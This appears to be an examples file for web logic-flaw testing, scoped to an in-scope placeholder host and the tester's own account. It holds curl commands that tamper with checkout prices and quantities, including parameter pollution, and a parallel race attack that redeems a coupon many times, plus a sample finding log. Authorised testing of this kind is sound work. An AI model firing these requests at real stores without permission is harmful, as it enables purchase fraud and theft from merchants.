# logic-flaws — Examples

Target `app.target.com` in scope, own account only.

## Example 1 — Price/quantity tampering on checkout

```bash
D=target.com
# baseline: add item (price 100) to cart
curl -s -b 'session=you' -X POST "https://app.$D/api/cart" -H 'Content-Type: application/json' \
  -d '{"item_id":42,"qty":1,"price":100}' -w '\n%{http_code}\n'

# tamper: negative qty, fractional price, string type, HPP
curl -s -b 'session=you' -X POST "https://app.$D/api/checkout" -H 'Content-Type: application/json' \
  -d '{"cart_id":7,"price":-100}' -w '\n%{http_code}\n'
curl -s -b 'session=you' -X POST "https://app.$D/api/checkout" \
  -d 'cart_id=7&price=100&price=0.01' -w '\n%{http_code}\n'
```

## Example 2 — Race on coupon redeem (double spend)

```bash
# capture POST /api/coupons/redeem {"code":"SAVE10"} in Burp, then:
# Turbo Intruder: race-single-packet-attack, 30 gates
# or CLI quick test:
seq 1 20 | xargs -P20 -I{} curl -s -o /dev/null -w '%{http_code}\n' -b 'session=you' \
  -X POST "https://app.$D/api/coupons/redeem" -H 'Content-Type: application/json' \
  -d '{"code":"SAVE10"}'
# then check balance/discount applied twice:
curl -s -b 'session=you' "https://app.$D/api/me/balance" | jq .
```

## Example 3 — Lead entry

```json
{ "flow": "coupon-redeem", "endpoint": "https://app.target.com/api/coupons/redeem",
  "class": "race", "detail": "20 concurrent redeems, 18x 200 + balance credited 18 times",
  "observed": "double/multi spend confirmed", "severity_hint": "high" }
```

Log to `logic-leads.json` + `notes/session-<date>.md`.
